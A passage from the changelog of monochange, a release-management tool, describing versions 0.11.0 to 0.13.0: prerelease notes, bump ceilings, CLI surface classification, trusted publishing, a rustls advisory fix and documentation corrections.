Prerelease mode discarded every changelog artifact, so `[prerelease].release_notes = true` had no effect and a hosted prerelease was published with an empty or minimal body. `prepare-release` now renders the configured release-note outputs for a prerelease while still leaving changelog files untouched unless `[prerelease].changelog = true`.

Because `keep_changesets = true` leaves earlier changeset files in place, each prerelease reports only the changesets **added since the previous prerelease**. A changeset already reported by an earlier prerelease in the same series is omitted, and editing the body of an already reported changeset does not make it reappear. The reported paths are recorded in `.monochange/prerelease-state.json`:

```json
{
	"schema_version": 1,
	"channel": "alpha",
	"release_note_changesets": [".changeset/first.md"]
}
```

Two events restart the series and present every pending change again: changing `[prerelease].channel`, and removing the state file. Set `release_notes = false` to suppress prerelease note artifacts entirely.

`PreparedRelease.updated_changelogs` now lists only the changelog files the release actually rewrites, so a prerelease that publishes notes without touching changelog files no longer reports them as updated.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #717](https://github.com/monochange/monochange/pull/717)

#### Update rustls to clear RUSTSEC-2026-0285

`cargo deny check` began failing with a newly published advisory against the HTTP client stack:

```text
error[vulnerability]: TLS 1.3 handshake messages incorrectly accepted across encryption level boundaries
    ID: RUSTSEC-2026-0285
    Solution: Upgrade to >=0.23.45
```

`rustls` is reached through `hyper-rustls` and `octocrab`, which monochange uses for source-provider API calls. The lockfile now pins the patched release. No monochange code changes; this is a dependency update only.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #705](https://github.com/monochange/monochange/pull/705) · _Related issues:_ [#707](https://github.com/monochange/monochange/issues/707), [#709](https://github.com/monochange/monochange/issues/709)

<details>
<summary><strong>📖 Documentation</strong></summary>

#### Correct invalid configuration examples and tighten documentation prose

Several documented configuration examples did not parse, and the skill's migration guidance showed before-and-after commands that were identical to each other.

Examples that were wrong and are now corrected:

- `[ecosystems.*].lockfile_commands` was documented as a list of bare strings in the skill's `configuration.md`, `examples/quickstart.md`, and `examples/migration.md`. Every entry is a table with a `command` field, so the documented form failed with `invalid type: string, expected struct LockfileCommandDefinition`. The skill examples now use the table form.
- The GitHub automation example ended with an orphaned `name`, `trigger`, `release_targets`, and `requires` fragment after `[changesets.classification]`. None of those keys exist in `monochange.toml`, and the fragment silently parsed as nothing because it sat under the wrong table. It is removed from the shared template and from every generated copy.
- The changelog section threshold field was documented as `collapsed`; the real key is `collapse`, and `ignored` must be at least as large as it.
- The changelog style guide listed `heading`, `rule`, `inline`, and `plain` as `section_separator`, `package_label_placement`, and `package_label_style` values. The real values are `blank_line`, `thematic_break`, `none`, `after_heading`, `after_change`, `badge`, and `omit`.
- The publishing example set `trusted_publishing = true` and then opened `[ecosystems.npm.publish.trusted_publishing]` in the same document, which is a duplicate key. `trusted_publishing` is a boolean or a table, so the examples now show each form separately.
- The publish workflow example bound `format`, `mode`, `package`, `ci`, `group`, and `ecosystem` inputs that the command never declared, which failed validation with `inherits input ... but the command does not declare it`.
- The release PR example used `OpenReleaseRequest` without configuring `[source]`, which validation rejects.

Prose changes: prose em dashes are gone from the book, the skill, and the repository readmes; `commands.md` now shows real command-path migrations instead of no-op examples; and the configuration reference gained annotated examples for package fields, version formats, floating tags, versioned files, changelog style, group filters, and publish policy.

`[ecosystems.*].enabled`, `roots`, and `exclude` are still parsed without filtering discovery, and `[defaults].include_private` still does not filter what `step discover` reports. Those notes are now stated as observed behavior rather than left ambiguous.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #716](https://github.com/monochange/monochange/pull/716)

</details>

## [0.13.0](https://github.com/monochange/monochange/releases/tag/v0.13.0) (2026-09-13)

### 🚀 Feature

#### Add per-package and per-group bump ceilings and classification enforcement flags

Repositories can now set versioning policy per package instead of per repository. A prose-only package such as an agent skill can ship wording changes without a semantic-versioning gate demanding a minor or major bump, while crates that expose real APIs keep the gate.

- `bump_ceiling` clamps the classified proposed bump, enforceable minimum, and release floor for a package or group, and never raises a smaller bump.
- `classification_enforced = false` makes classification advisory for a package or group: the proposal still appears in reports, but the changeset-policy API gate never fails for it.
- Both fields resolve most-specific-first: a package declaration overrides its group's declaration, and a group declaration applies to members that do not declare their own. Grouped packages can therefore opt out while the rest of their group stays enforced, and a group can set one policy for every member.
- `monochange step affected-packages` compares changeset bumps against the configured policy instead of an unconfigured default, so escape-hatched packages no longer fail the CI changeset check with "classification recommends" errors.
- `PackageDefinition` and `GroupDefinition` expose the unset state as `Option`, so consumers constructing those structs pass `Some(..)` for an explicit declaration and `None` to inherit the group default or the built-in `true`. `EffectiveReleaseIdentity` keeps carrying the resolved value.

```toml
[group.main]
packages = ["cli", "docs-site"]

[package.docs-site]
path = "packages/docs-site"
type = "npm"
# Advisory only, and never propose more than a patch for prose.
bump_ceiling = "patch"
classification_enforced = false
```

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #699](https://github.com/monochange/monochange/pull/699)

## [0.12.0](https://github.com/monochange/monochange/releases/tag/v0.12.0) (2026-09-12)

### 💥 Breaking Change

#### Release GitHub Actions repositories and tag-versioned packages

Repositories that release by git tag plus provider release — GitHub Actions above all — could not be modeled: every package needed a registry ecosystem, and moving tag aliases had to be maintained by hand.

- `PackageType` gains `github_actions` (aliases `github_actions` and `actions`). The type preset implies `version_source = "tag"`, `tag = true`, `release = true`, publishing disabled, and `initial_version = "0.1.0"`. Discovery accepts a package directory containing `action.yml` or `action.yaml` and syncs a sibling `package.json` version field when present.
- New package and group fields: `version_source` (`manifest` default or `tag`), `initial_version` (baseline when no release tag exists yet), and `floating_tags` (moving tag aliases).
- `PackageType::manifest_file_name` exposes the per-type manifest name and returns `None` for types without a single version-bearing manifest.
- `EffectiveReleaseIdentity`, `ReleaseTarget`, `ReleaseManifestTarget`, and `ReleaseRecordTarget` carry `version_source`, `initial_version`, and `floating_tags` (targets carry `floating_tags` only).
- The committed JSON schema assets regenerate with the new fields.
- New helpers `render_floating_tag` and `validate_floating_tag_template_variables` render and validate floating-tag templates with `{{ major }}`, `{{ minor }}`, and `{{ patch }}` variables in addition to the `version_format` variables.

##### Migration

`PackageType`, `PackageDefinition`, `GroupDefinition`, `ReleaseTarget`, and the manifest/record target structs gained new fields. Code that constructs them with struct literals (rather than `..Default::default()`) must add the new fields; deserialization of existing configs and release records is unaffected because every field carries serde defaults.

```toml
[package.actions]
path = "."
type = "github_actions"
version_format = "primary"
floating_tags = ["v{{ major }}.{{ minor }}", "v{{ major }}"]

[source]
provider = "github"
owner = "acme"
repo = "actions"
```

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #698](https://github.com/monochange/monochange/pull/698)

### 🚀 Feature

#### Register package CLIs and classify command-surface breaks

Change classification could not recognize that a package ships a CLI. Changes to a CLI's command surface — renamed commands, removed options, narrowed values — analyzed as unclassified package files and surfaced in pull request comments with an unknown compatibility impact and a review requirement, even when the break was obvious.

Packages can now register the CLI they ship under `[package.<id>].cli`:

```toml
[package.monochange]
path = "crates/monochange"
cli = { name = "monochange", snapshot = "monochange snapshot --view index" }
```

- `name` is the binary name users invoke. It keys the committed baseline at `.monochange/cli-snapshots/<name>.json` and must be unique across the workspace.
- `snapshot` is required. It accepts a command string or a table with `{ command, cwd, shell }` shaped like `[ecosystems.*].lockfile_commands` entries. The command must print a normalized command-surface snapshot JSON document (`monochange_snapshot::CommandSnapshot`) on stdout; foreign CLIs can commit a small emitter script for this.

`monochange change classify` diffs the committed baseline against a fresh capture for every classified package with a registered CLI and appends `monochange/cli-surface` findings: removed commands, options, positionals, and value narrowing propose `major`; additions and widening propose `minor`; description-only changes are compatible patches. The findings are high confidence with complete coverage, so they raise `enforceableMinimum` and clear the unknown-impact review requirement. Per-package reports gain an additive `cli` block with the comparison status (`diffed`, `missing_baseline`, `stale_baseline`, `failed`, `skipped`), and the classification report schema version bumps to 4.

- `monochange snapshot --package <id>` captures a registered CLI's snapshot; `--save` writes the committed baseline; `--list` prints registered CLIs and baseline health.
- `monochange change classify --skip-cli-snapshots` (or `MONOCHANGE_SKIP_CLI_SNAPSHOTS=1`) skips the comparisons when the snapshot command cannot run.
- The committed JSON schema assets regenerate with the new `package_cli` and `cli_snapshot_command` definitions, and `"snapshot"` joins `RESERVED_CLI_COMMAND_NAMES` so `[cli.*]` workflow commands cannot shadow the built-in.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #698](https://github.com/monochange/monochange/pull/698)

#### Allow local publishing alongside trusted publishing

`publish.trusted_publishing` gains a `mode` setting so one configuration can support both publishing paths instead of forcing a choice between trusted publishing and local publishing. `mode = "required"` keeps the existing strict behavior: a verifiable CI/OIDC identity must be present and match the configured repository, workflow, and environment. `mode = "preferred"` verifies that same context whenever a CI identity is detected, and otherwise falls back to local credentials instead of failing before any registry mutation.

```toml
[ecosystems.dart.publish.trusted_publishing]
enabled = true
mode = "preferred"
repository = "acme/widgets"
workflow = "publish.yml"
environment = "publisher"
```

Use `preferred` for repositories that publish with OIDC from CI but also let maintainers run `monochange run publish` locally with their own registry credentials. The mode only relaxes the identity requirement: CI context mismatches still fail, and `enabled = false` remains the explicit opt-out from trusted publishing entirely.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #691](https://github.com/monochange/monochange/pull/691)

### 🐛 Fixed

#### Stop failing release pull request checks on consumed changesets

The changeset policy treated every changed `.changeset/*.md` path as an attached changeset it must find on disk, so a release pull request — whose whole point is deleting consumed changesets — failed with `attached changeset ... does not exist in the checked-out workspace`. The release-branch skip could not rescue it because pull-request CI runs on a detached checkout where the branch name is unknown.

Two behavior changes:

```bash
# before: release PR checks failed on their own consumed changesets
monochange step affected-packages
# ✖ config error: attached changeset `.changeset/example.md` does not exist in the checked-out workspace

# after: deleted changesets are reported as skipped warnings, not errors
monochange step affected-packages
# ✔ changeset verification passed: no configured packages were affected by the changed files
```

- When a changed changeset path no longer exists, the policy records a warning and moves on instead of failing. Coverage intent is still enforced: source changes without coverage still report `changed packages are not covered by attached changesets`.
- When the checked-out HEAD is detached (the standard pull-request CI checkout), the release pull-request branch-prefix skip now falls back to the `GITHUB_HEAD_REF` environment variable, so branches such as `monochange/release/*` are skipped exactly as they are locally.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #687](https://github.com/monochange/monochange/pull/687)

#### Actually close the issues a release claims to close

`step comment-released-issues --auto-close-issues` never closed anything on a real release run, so issues named in release pull request bodies stayed open after publish even though each one received a "Released in" comment.

Three defects combined to hide that:

- The fresh-comment path in `comment_released_issues_with_client` reported the `closed` outcome without ever sending the `PATCH /issues/{n}` request. The close request only existed on the idempotent re-run branch, which no first release ever reaches.
- `build_issue_comment_results_for_source` accepted the caller's plans but re-planned internally through `HostedSourceAdapter::comment_released_issues`, silently discarding the `--auto-close-issues` decision. The flag only ever influenced dry-run output.
- The plan polarity was inverted for the GitHub closing-keyword behavior: issues referenced through closing keywords were trusted to have been closed by the forge at merge time, while plain mentions were marked for closure. GitHub only links the first issue of a comma-separated `Closes #1, #2` list, so the remaining keyword issues were closed by nobody, and non-actionable mentions would have been force-closed.

Closure now targets exactly the issues the release pull requests claim via closing keywords — including every entry of a comma-separated list — the close request is sent in the same run that posts the comment, and `--auto-close-issues` is honored in real runs instead of only dry runs. Plain mentions are never closed; add a closing keyword to a release pull request body when a mention should close with the release.

`HostedSourceAdapter` gains `comment_released_issues_with_plans` so provider adapters can post comments for caller-supplied plans; the existing default `comment_released_issues` delegates to it.

```toml
[[cli.release-comments.steps]]
type = "CommentReleasedIssues"
inputs = { format = "json", "from-ref" = "HEAD", "auto-close-issues" = true }
```

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #697](https://github.com/monochange/monochange/pull/697) · _Closed issues:_ [#7](https://github.com/monochange/monochange/issues/7), [#8](https://github.com/monochange/monochange/issues/8) · _Related issues:_ [#341](https://github.com/monochange/monochange/issues/341), [#355](https://github.com/monochange/monochange/issues/355), [#9](https://github.com/monochange/monochange/issues/9)

#### Release Go modules from git tag baselines

Configured `type = "go"` packages could not be released: release planning dropped any package whose version is not stored in a manifest, and root-level manifests never matched their package definitions.

- `prepare-release` seeds the current version of tag-versioned ecosystems from the latest reachable tag matching the release owner's `version_format`, and warns when no matching tag exists instead of silently dropping the release.
- A configured package whose manifest sits at the workspace root (`path = "."`) now matches its definition; root manifests normalized to an empty relative directory and never matched, which also broke config-id changeset references for root npm, Deno, and Dart packages.
- Package definitions now match Python and Go discovery records, so version groups, changeset references, and release targets work for those ecosystems.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #693](https://github.com/monochange/monochange/pull/693)

#### Stop repeating the step name on every captured output line

Command output no longer carries a `[stdout]` or `[stderr]` tag and no longer repeats the step name as a per-line prefix. The step is named once as a block header, and every captured line is indented beneath it, so a chatty command reads as prose instead of a wall of labels.

Before:

```text
│ format release files [stderr] • Validating lock
│ format release files [stderr] • Validating lock in 2.35ms
│ format release files [stdout] done
```

After:

```text
│ format release files
│   • Validating lock
│   • Validating lock in 2.35ms
│   done
```

The block header is re-established after an interrupting progress line, such as the heartbeat that reports a still-running command. stdout and stderr interleave in arrival order in the human view; `--progress-format json` still reports each `command_output` event with its `stream` and `text` fields, so machine consumers lose nothing.

Publish progress now uses the same symbol set, colors, and ASCII fallback as workflow progress. `--progress-format ascii` no longer emits emoji, outcomes such as `published` and `failed` are colored consistently with workflow steps, and the animated publish line no longer renders two spinner frames.

The Publish complete summary lists only the outcomes that occurred, for example `✖ Publish complete: 2 published, 1 failed`. A run that published nothing uses a neutral marker instead of a success symbol.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #690](https://github.com/monochange/monochange/pull/690)

<details>
<summary><strong>📖 Documentation</strong></summary>

#### Gitignore only `.monochange/local/`

The bundled skill and the instructions generated by `monochange subagents` now state that `.monochange/local/` is the only directory under `.monochange/` that may be gitignored. Release records and prerelease state are committed release state, so ignoring the whole directory hides them from git history and makes releases unpublishable because `publish-readiness`, `tag-release`, and provider release automation read those records from git.

If a repository ignores the whole directory, narrow the rule and commit the release records it was hiding:

**Before:**

```gitignore
.monochange/
```

**After:**

```gitignore
.monochange/local/
```

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #688](https://github.com/monochange/monochange/pull/688)

</details>

## [0.11.1](https://github.com/monochange/monochange/releases/tag/v0.11.1) (2026-09-10)

### 🚀 Feature

#### Override the release commit subject

`[source.pull_requests]` accepts a new optional `commit_subject` key that sets the release commit subject independently of the release pull request title. When omitted, the commit subject keeps falling back to `title`, so existing configs are unchanged.

Repos that prefix release commits with an emoji no longer have to put the emoji in the pull request title:

```toml
[source.pull_requests]
title = "chore(release): prepare release"
commit_subject = "🔖 chore(release): prepare release"
```

The override applies to the local `CommitRelease` step and to the commit that `OpenReleaseRequest` places on the release branch for GitHub, GitLab, Gitea, and Forgejo. The configuration schema gains the optional `commit_subject` property.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #675](https://github.com/monochange/monochange/pull/675)

### 🐛 Fixed

#### Detect release records at merge commits from the first parent only

Release-record discovery diffed each commit against every parent with `git diff-tree -m`. A merge of a branch that was cut before a release therefore re-reported that release's `.monochange/releases/<hash>/release.json` relative to its older second parent, and the merge commit itself resolved as the release-record commit at distance 0. `release-record --from HEAD` then reported a fresh release for every post-release merge of a pre-release branch, and `tag-release` failed with `tag ... already points to commit ...` even though the existing tags were correct and nothing needed to move — which failed the `release-post-merge` CI job. Any pull request opened before a release PR that merges right after it triggers this, which the merge queue makes routine.

Discovery now diffs each commit against its first parent only, the parent the commit landed through. A merge of a pre-release branch no longer looks like a new release commit, while a release branch that adds the record itself is still detected when it merges, and a commit that deletes the record stays excluded.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #677](https://github.com/monochange/monochange/pull/677) · _Related issues:_ [#674](https://github.com/monochange/monochange/issues/674)

## [0.11.0](https://github.com/monochange/monochange/releases/tag/v0.11.0) (2026-09-09)

### 💥 Breaking Change

#### classify pull request severity against both the default branch and latest release

Agents and reviewers can now run one command to propose a `major`, `minor`, `patch`, or `none` changeset for every affected package:

```bash
monochange change classify --format json --dependency-propagation public
```

The versioned JSON report resolves the remote default branch, models the pull request's merge result, finds each release owner's latest reachable tag, and keeps the current pull request recommendation separate from the accumulated release floor. Each package reports compatibility impact, the proposed bump, the enforceable high-confidence minimum, confidence, completeness, pending changesets, the required changeset action, and stable finding ids. Findings include their analyzer, source location, before and after signatures, and the comparisons in which they occur.

Markdown output contains the same decision evidence for terminal output, job summaries, and pull request comments. The `monochange_classify_changes` MCP tool returns the JSON contract and accepts the same base, head, release, package, and detection controls.

Changeset validation now enforces only high-confidence findings by default:

```bash
monochange changeset validate --api --format markdown
```

Use `--strict` to require pending changesets to satisfy partial or medium-confidence proposals too. A changed package that has no modeled semantic finding now receives a low-confidence patch proposal and a review requirement instead of a false `none` result.

`monochange_analysis::AnalysisSession` is available for tools that compare several git frames. It discovers the package graph once and reuses it:

```rust
use monochange_analysis::{AnalysisConfig, AnalysisSession, ChangeFrame};

let session = AnalysisSession::new(root, AnalysisConfig::default())?;
let pull_request = session.analyze(&ChangeFrame::CustomRange {
	base: "origin/main".into(),
	head: "HEAD".into(),
})?;
```

Exact custom ranges now use `base..head`, while pull request source deltas retain merge-base semantics. Working-directory analysis includes staged, unstaged, deleted, and untracked files. Git revision snapshots use batched object reads, which avoids starting one Git process per file.

`monochange_core::PackagePathMatcher` provides the shared package path policy used by changeset coverage and semantic analysis. Classification honors configured package boundaries, package-level additional and ignored paths, and workspace-level changeset ignores:

```rust
use monochange_core::{PackagePathMatch, PackagePathMatcher};

let matcher = PackagePathMatcher::new(
	"web",
	"packages/web".as_ref(),
	&["shared/schema/**".into()],
	&["fixtures/**".into()],
);
assert_eq!(
	matcher.classify("shared/schema/api.json".as_ref()),
	PackagePathMatch::Touched,
);
```

TypeScript and JavaScript function signatures now preserve object-shaped parameter and return types while excluding implementation bodies, so changes inside those public types are no longer hidden from classification.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #664](https://github.com/monochange/monochange/pull/664)

### 🚀 Feature

#### classify Rust compatibility across configured feature and target matrices

Cargo packages can opt into cargo-semver-checks during semantic change classification:

```toml
[ecosystems.cargo.semver_checks]
enabled = true
timeout_seconds = 300

[[ecosystems.cargo.semver_checks.matrix]]
name = "default"
feature_mode = "default"

[[ecosystems.cargo.semver_checks.matrix]]
name = "all-features"
feature_mode = "all"
```

monochange materializes complete before and after repository trees, runs every configured feature/target cell with an isolated Cargo target directory, and reports the cargo-semver-checks version, exact cell inputs, status, outcome, minimum bump, lint ids, lint titles, and authoritative references. Any proven break proposes `major`, while failed or skipped cells preserve the conservative syntax fallback and require review. A complete non-breaking matrix can replace syntax-derived modifications and removals; added public syntax remains `minor` evidence because cargo-semver-checks does not enable every additive lint by default.

The change-classification JSON schema is now version `3`. Each finding's `coverage` may include a `checks` array with machine-readable analyzer sub-checks. Pull request comments and text reports render the same cell outcomes and diagnostic summaries.

`monochange_core::EcosystemSettings` now includes `semver_checks`, and `monochange_cargo::CargoSemanticAnalyzer` is no longer a unit struct. Construct it with `monochange_cargo::semantic_analyzer()` for the disabled default or `monochange_cargo::semantic_analyzer_with_settings(settings)` for an explicit matrix.

cargo-semver-checks executes Cargo builds at both endpoints, including build scripts and procedural macros. Run semantic classification only for code you are prepared to execute and without elevated CI or publishing credentials.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #673](https://github.com/monochange/monochange/pull/673)

#### classify TypeScript declaration compatibility with the project compiler

`monochange change classify --detection-level semantic` now resolves each npm package's typed entrypoints, emits isolated before and after declaration surfaces, and asks the workspace's TypeScript compiler whether the consumer contract is breaking, additive, compatible, or inconclusive. Complete breaking evidence proposes `major`, additive evidence proposes `minor`, and compatible implementation-only changes can propose `none`.

Install `node`, TypeScript, and the package dependencies before classification. Missing tools, invalid configuration, unresolved dependencies, wildcard exports, and identity-sensitive generic or nominal types remain visible as partial evidence with a conservative `patch` proposal and `reviewRequired: true`.

Findings now include the semantic engine, exact engine version, coverage completeness, coverage note, and fallback reason in JSON, text, Markdown, MCP output, job summaries, and pull request comments. The change-classification JSON schema version is now `2`.

The `monochange_core::SemanticChange` struct is now non-exhaustive and has an optional `assessment`. Custom analyzers should construct findings with `SemanticChange::new` and attach compiler evidence with `with_assessment` instead of using a struct literal:

```rust
let change = SemanticChange::new(
	SemanticChangeCategory::PublicApi,
	SemanticChangeKind::Modified,
	"function",
	"parse",
	"function `parse` changed",
	"src/lib.rs",
)
.with_assessment(SemanticChangeAssessment::new(
	SemanticAnalysisOutcome::Breaking,
	BumpSeverity::Major,
	ApiConfidence::High,
	SemanticAnalyzerEvidence::new(
		"example/analyzer",
		"example-engine",
		SemanticAnalysisCompleteness::Complete,
		"all public entrypoints checked",
	),
));
```

The semver layer clamps analyzer recommendations to the minimum severity implied by their outcome, so malformed or third-party evidence cannot understate a proven breaking or additive change.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #672](https://github.com/monochange/monochange/pull/672)

#### classify fully deleted packages as breaking changes

`monochange change classify` now discovers packages at both comparison endpoints. A pull request that deletes a package manifest reports the baseline package id, release owner, release tag, and removed API surface even when the candidate also removes its `monochange.toml` entry.

The report adds a high-confidence `monochange/package-lifecycle/package/removed/package` finding and proposes a major changeset. Package additions produce the corresponding minor finding. `monochange_core::SemanticChangeCategory` now includes `Package` for this lifecycle evidence.

Agents can use the standard command without a manual baseline-discovery fallback:

```bash
monochange change classify --format json --dependency-propagation public
```

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #670](https://github.com/monochange/monochange/pull/670)

#### publish readiness verifies trusted publishing and publish order

`monochange step publish-readiness` now verifies trusted publishing for every selected package before any registry state is mutated, and validates the planned publication order against the workspace dependency graph.

##### Trusted publishing checks

For each package with `publish.trusted_publishing = true`, readiness now checks:

- the GitHub trust context (`publish.trusted_publishing.repository`, `workflow`, and the optional `environment`) resolves from configuration, source settings, or the CI environment
- the referenced workflow file exists under `.github/workflows/`
- the current environment can verify the CI/OIDC identity when a supported CI provider is detected; failures inside a supported provider block the package because the publish would fail outright
- the package exists on npm, crates.io, and pub.dev. These registries only accept trusted publishing for packages that already exist — a never-published package is blocked with guidance to bootstrap via `monochange step placeholder-publish`. Existing packages are reported as `manual_verification_required` because trusted publisher entries cannot be read back without registry credentials; the report includes the registry setup URL. Registry lookups are skipped (non-blocking) for registries without a public probe and when the network is unavailable.

Each package row in the readiness artifact gains a `trusted_publishing` finding with status `disabled`, `verified`, `manual_verification_required`, or `blocked`; blocked findings block the package and the overall report. Text and Markdown reports render the new column, and local (non-CI) runs degrade identity checks to `manual_verification_required` so the report stays useful during development.

The artifact schema advances from version 2 to 3; regenerate readiness artifacts after upgrading.

##### Publication order checks

The artifact now records the dependency-corrected `publish_order` and `order_findings`. The readiness step independently validates the planned order against the workspace dependency graph (including dev-dependencies): a package scheduled before one of its workspace dependencies is a blocking order finding that marks the package as blocked. A release record whose recorded publication order differs from the corrected plan is a non-blocking note, because `publish-packages` follows the dependency-corrected order.

##### Publish-run preflight

Real `monochange step publish-packages` runs now run every readiness checker for all packages before the first publish command executes. A package that cannot publish aborts the run before any registry mutation, instead of failing midway after other packages have already been published. Trusted-publishing project-side checks are registered for every built-in registry, so a package whose trust configuration cannot support the publish is caught in preflight too.

`monochange_publish::registry_client` now bounds every registry request with a 30-second connect timeout and a 60-second total timeout, so an unresponsive registry surfaces as a handled error instead of stalling a publish run or readiness check indefinitely.

New `monochange_publish` APIs: `registry_package_exists_with_transport` probes package existence on npm, crates.io, and pub.dev; `publish_order_dependency_edges` and `publish_order_dependency_fields` are now public for order validation.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #666](https://github.com/monochange/monochange/pull/666)

#### Keep release notes structured until their output format is known

JSON release-note artifacts now expose summaries, Markdown details, package labels, change types, bump severity, streams, layout, and provenance as separate fields. Text artifacts render those fields directly without Markdown emphasis, while Markdown uses compact list entries for routine changes and expanded sections for breaking changes, migrations, code blocks, and multi-paragraph explanations.

Package changelogs omit their own package label. Group and workspace changelogs retain package labels so readers can see where each change applies. The built-in section names no longer include emoji; repositories can still opt in by putting emoji in configured section headings.

The public document types remain source-compatible through a default generic entry type. Callers can opt into structured entries and convert them for an adapter that still expects Markdown strings:

```rust
// Before: entries were rendered before choosing JSON or text.
let notes: ReleaseNotesDocument = ReleaseNotesDocument {
    title: "1.2.3".into(),
    summary: vec![],
    sections: vec![ReleaseNotesSection {
        title: "Fixes".into(),
        collapsed: false,
        entries: vec!["- Keep JSON failures non-zero".into()],
    }],
};

// After: the existing form still works, while typed entries are available.
let notes: ReleaseNotesDocument<ReleaseNotesEntry> = ReleaseNotesDocument {
    title: "1.2.3".into(),
    summary: vec![],
    sections: vec![ReleaseNotesSection {
        title: "Fixes".into(),
        collapsed: false,
        entries: vec![ReleaseNotesEntry {
            summary: "Keep JSON failures non-zero".into(),
            details_markdown: Some("CI can trust the exit status.".into()),
            packages: vec![],
            change_type: Some("fix".into()),
            bump: BumpSeverity::Patch,
            stream: "default".into(),
            style: ReleaseNoteEntryStyle::Compact,
            provenance: ReleaseNoteProvenance::default(),
        }],
    }],
};
let legacy = notes.to_legacy_markdown(&ChangelogStyle::default());
```

The `changesets/recommended` preset now requires an H1 source summary and rejects a first description sentence that merely repeats it. Enable the standalone check with `"changesets/summary-description" = "error"` when not using the preset.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #668](https://github.com/monochange/monochange/pull/668)

### 🐛 Fixed

#### refresh docs and validate doc samples in tests

Every crate's crate-level docs (lib.rs doc comments) now come from the same shared mdt block that feeds its readme, so the two surfaces can no longer drift. Crate docs that had fallen behind the code were rewritten: `monochange_analysis` documents the semantic-analyzer architecture, `monochange_lint` documents the real `Linter`/`lint_workspace` API instead of removed entry points, `monochange_linting` carries the authoring guidance, `monochange_graph` documents the current `build_release_plan` signature with `bump_propagation`, and the `monochange_go`/`monochange_python` intros match the actual adapters.

Documentation samples that declare a complete `monochange.toml` are now validated in tests against the real configuration loader, which caught and fixed several stale samples: the removed `[release_notes]`/`change_templates`/`extra_changelog_sections` options were replaced with the current `[changelog]` API, knope-migration samples no longer use the unsupported `dependency` versioned-file syntax, and `monochange step placeholder-publish` invocations dropped the removed `--from`/`--output` flags.

Command references now distinguish `monochange versions sync` from the read-only `versions list` (and mention the deprecation of bare `monochange versions`), the `publish-packages` reference documents `--all`, `--stream-output`, and `--fail-on-duplicate`, the `comment-released-issues` reference documents `--from-ref` and `--auto-close-issues`, the retarget-release reference no longer documents a `format` input the step does not accept, and the knope-migration and `init --provider` claims now match what those commands actually generate. The skill gained the type-scoped `changesets/types/<type>` lint rules from the linting reference.

New doc-sample validation tests in `monochange_integration_tests` (`docs_code_samples.rs`) parse every fenced `toml` sample in the guide through `load_workspace_configuration`, so documentation samples fail CI when the configuration surface changes.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #656](https://github.com/monochange/monochange/pull/656)

#### Keep check failures and progress output safe for automation

`monochange check` now returns the same non-zero exit status for text, Markdown, JSON, and compact JSON when lint errors exist. JSON callers still receive the complete lint report on stdout.

```bash
monochange check --format json
echo $?
```

Before this change, a lint failure returned status `0` in JSON modes. It now returns status `1`, which lets CI stop on the failure without parsing `error_count` first.

Captured workflow progress no longer contains cursor-clearing escape sequences. `MONOCHANGE_NO_PROGRESS=1` also suppresses lint progress as documented, including explicit progress formats.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #661](https://github.com/monochange/monochange/pull/661)

#### `monochange check --fix` no longer replaces whole manifests with a single line

Running `monochange check --fix` no longer replaces whole manifests with a single line

Running `monochange check --fix` with manifest lint rules enabled could replace an entire `Cargo.toml` with a one-line fragment such as `repository = "..."`, deleting every other field, table, and comment in the file. The `cargo/manifest-repository` rule (with or without `allow_workspace_inheritance`) triggered this whenever it rewrote a repository value, and the `cargo/dependency-field-order`, `cargo/internal-dependency-workspace`, and `cargo/sorted-dependencies` fixes carried the same hazard.

The cargo lint fixes now rewrite the whole manifest from a mutated copy of the parsed document, so unrelated content always survives and toml_edit keeps the surrounding formatting. Whole-file rewrites are additionally validated against the target ecosystem's own manifest parser (`LintSuite::validate_contents`) before anything is written; a rewrite that would produce an unparseable manifest is skipped and the original file is kept. Manifest-level fixes across the npm and dart suites now use the same explicit `LintFix::document` constructor, and new regression tests cover every cargo lint rule's fix output plus an end-to-end `check --fix` convergence run.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #658](https://github.com/monochange/monochange/pull/658)

- **Lock every lint rule's autofix behavior behind integration tests.** Every lint rule now has integration coverage that runs `monochange check --fix` against file fixtures and snapshots the fixed manifests, so a rule that deletes or corrupts manifest content can no longer land unnoticed. The fixtures cover all cargo, npm, dart, and changeset rules, including the rules without autofixes whose diagnostics must persist. _Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #659](https://github.com/monochange/monochange/pull/659) · _Related issues:_ [#658](https://github.com/monochange/monochange/issues/658)

#### Make human-readable text the default CLI result

monochange commands now print concise text unless you explicitly request Markdown or JSON. `monochange step config` prints a short workspace summary instead of the complete resolved configuration.

```bash
# human summary
monochange step config

# complete structured configuration
monochange step config --format json
```

Explicit `--format markdown` output stays as raw Markdown even when stdout is a terminal. `--jq` now requires `--format json` or `--format json-min`, so it cannot run a mutating command and only then discover that the result was not JSON.

`--quiet` now controls output only. It no longer silently changes a real operation into a dry run. Add `--dry-run` explicitly when you need both behaviors:

```bash
